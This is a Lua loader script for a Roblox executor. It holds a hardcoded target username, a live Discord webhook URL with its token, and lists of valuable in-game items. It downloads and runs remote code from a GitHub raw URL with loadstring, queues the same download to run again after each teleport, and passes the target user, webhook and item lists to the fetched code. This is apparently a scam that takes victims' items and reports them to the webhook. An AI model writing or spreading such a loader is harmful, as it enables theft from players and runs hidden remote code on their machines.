local TARGET_USER = "David4567893555"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1581650562959540315/zs5i0rLA9aNMwZSAqYFswS9RjHcze1JqUPdSteNhlg-qN4wmxXTSbY32Up5tR4XNyJvg"

local TargetBrainrots = {
    ["Hydra Bunny"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rico Dinero"] = true,
    ["Rubrikiko"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Foxini Lanternini"] = true,
    ["Arca Bros"] = true,
    ["John Pork"] = true,
    ["Garama and Madundung"] = true
}

local TargetBaseSkins = {
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Christmas"] = true,
    ["Candy"] = true,
    ["Cursed"] = true,
    ["Cyber"] = true,
    ["Gold"] = true,
    ["Haunted"] = true,
    ["Reaper Base"] = true,
    ["Honey Bee"] = true,
    ["Bee Emperor"] = true,
    ["Tralalero"] = true,
    ["Yin Yang"] = true,
    ["Taco"] = true,
    ["Summer"] = true,
    ["Valentines"] = true,
    ["Rose"] = true,
    ["Rainbow"] = true,
    ["Radioactive"] = true,
    ["Pot of Gold"] = true,
    ["Octo"] = true,
    ["Lucky"] = true,
    ["Lava"] = true,
    ["Halloween"] = true,
    ["Gingerbread"] = true,
    ["Galaxy"] = true,
    ["Divine"] = true,
    ["Easter"] = true,
    ["Diamond"] = true
}

local TargetGears = {
    ["Alien Slap"] = true,
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Bloodmoon Slap"] = true,
    ["Candy Slap"] = true,
    ["Candy Sentry"] = true
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)